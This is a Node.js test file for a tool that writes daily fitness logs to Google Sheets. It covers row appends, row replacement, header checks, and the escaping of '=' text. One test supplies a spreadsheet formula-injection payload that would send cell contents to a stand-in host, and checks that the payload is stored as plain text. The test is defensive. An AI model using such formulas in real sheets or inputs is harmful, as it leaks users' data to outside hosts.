import { test } from "node:test";
import assert from "node:assert/strict";
import { dayRequests, SHEET_IDS } from "../tools/sheetops.mjs";

const day = { v: 1, date: "2026-12-25", session: "Pull A", weight: { kg: 80.1, method: "post-workout-gym" }, steps: 9000, stepsPartial: false, foodPartial: false, waistCm: null, source: "chat",
  activities: [], meals: [{ label: "Lunch", text: "rice", kcal: 400, protein: 20 }], workout: [{ raw: "Face pull", name: "Face pull", sets: [{ w: 50, r: 12 }], repsOnly: null }], feedback: null };

test("a new day is appended to each tab; dates stay text and the Days row gets its kcal formulas", () => {
  const reqs = dayRequests(day);
  const appends = reqs.filter(r => r.appendCells);
  assert.deepEqual(appends.map(r => r.appendCells.sheetId), [SHEET_IDS.Days, SHEET_IDS.Meals, SHEET_IDS.Lifts]);
  const daysRow = appends[0].appendCells.rows[0].values;
  assert.deepEqual(daysRow[0], { userEnteredValue: { stringValue: "2026-12-25" } });
  assert.deepEqual(daysRow[2], { userEnteredValue: { numberValue: 80.1 } });
  assert.deepEqual(daysRow[5], { userEnteredValue: { boolValue: false } });
  assert.ok(daysRow[14].userEnteredValue.formulaValue.startsWith("=IF(COUNTIF(Meals!A:A"));
  assert.equal(reqs.filter(r => r.deleteDimension).length, 0);
});

test("replacing a day deletes its old rows bottom-up first", () => {
  const colA = { Days: [["Date"], ["2026-12-24"], ["2026-12-25"]], Meals: [["Date"], ["2026-12-25"], ["2026-12-24"], ["2026-12-25"]], Lifts: [["Date"]], Activities: [["Date"]] };
  const reqs = dayRequests(day, colA);
  const dels = reqs.filter(r => r.deleteDimension).map(r => [r.deleteDimension.range.sheetId, r.deleteDimension.range.startIndex]);
  assert.deepEqual(dels, [[SHEET_IDS.Days, 2], [SHEET_IDS.Meals, 3], [SHEET_IDS.Meals, 1]]);
  assert.ok(reqs.findIndex(r => r.deleteDimension) < reqs.findIndex(r => r.appendCells));
});

test("text that starts with = is written as text; only the kcal columns are formulas", () => {
  const sneaky = { ...day, meals: [{ label: "Lunch", text: '=IMAGE("https://x.example/?"&A1)', kcal: 400, protein: 20 }], feedback: { diet: null, training: null, steps: null, summary: "= same as Tuesday" } };
  const reqs = dayRequests(sneaky);
  const all = JSON.stringify(reqs);
  assert.ok(!all.includes('"formulaValue":"=IMAGE'));
  assert.ok(!all.includes('"formulaValue":"= same'));
  assert.equal((all.match(/formulaValue/g) || []).length, 2);
});

test("a column-A read without its header row is refused", () => {
  assert.throws(() => dayRequests(day, { Days: [["2026-12-24"]], Meals: [["Date"]], Lifts: [["Date"]], Activities: [["Date"]] }), /header/);
});
